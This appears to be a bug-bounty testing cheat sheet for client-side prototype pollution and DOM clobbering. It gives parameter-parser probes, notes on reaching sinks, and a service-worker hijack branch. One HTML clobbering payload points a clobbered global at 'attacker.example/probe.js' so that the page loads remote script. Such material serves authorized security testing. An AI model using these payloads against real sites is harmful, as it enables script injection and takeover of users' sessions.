# Prototype and DOM clobbering payload workbench

## Pollution source probes

Try only syntaxes matching the application's parameter parser. A single successful source probe proves a primitive, not a bounty finding.

```text
?__proto__[cshMarker]=CSH_7f2
?__proto__.cshMarker=CSH_7f2
?constructor[prototype][cshMarker]=CSH_7f2
#__proto__[cshMarker]=CSH_7f2
```

After a clean reload, inspect `Object.prototype.cshMarker` and a newly created plain object's inherited value. Then find an **undefined** property read from an affected object that reaches a real sink. If the target blocks `__proto__` but accepts `constructor.prototype`, inspect the parser's nested-key behavior; this alternative is documented in [PortSwigger's client-side guidance](https://portswigger.net/web-security/prototype-pollution/client-side). Avoid setting common keys such as `toString` during discovery because they can break the page and hide the gadget.

## Named-element clobbering

When attacker HTML survives sanitization and the application reads a global such as `window.appConfig.base`, test whether named anchors can produce the required object shape:

```html
<a id="appConfig"></a><a id="appConfig" name="base" href="https://attacker.example/probe.js?"></a>
```

This form is useful only if the application actually reads `window.appConfig.base` or an equivalent named property and passes it to a meaningful sink. Preserve the exact resolved property value at the read and the eventual `script.src`, `importScripts`, or URL sink. [PortSwigger's CSP clobbering research](https://portswigger.net/research/bypassing-csp-via-dom-clobbering) shows why a trailing `?` can absorb a script-name suffix. CSP still must allow the resulting request.

## Service-worker branch

If attacker-controlled route data reaches `serviceWorker.register()` or `importScripts()`, record the worker URL, scope, script response MIME type, and whether a victim page is controlled after a fresh navigation. A clobbered URL alone does not prove persistent control. The [original service-worker research](https://portswigger.net/research/hijacking-service-workers-via-dom-clobbering) describes the required import path and browser conditions.
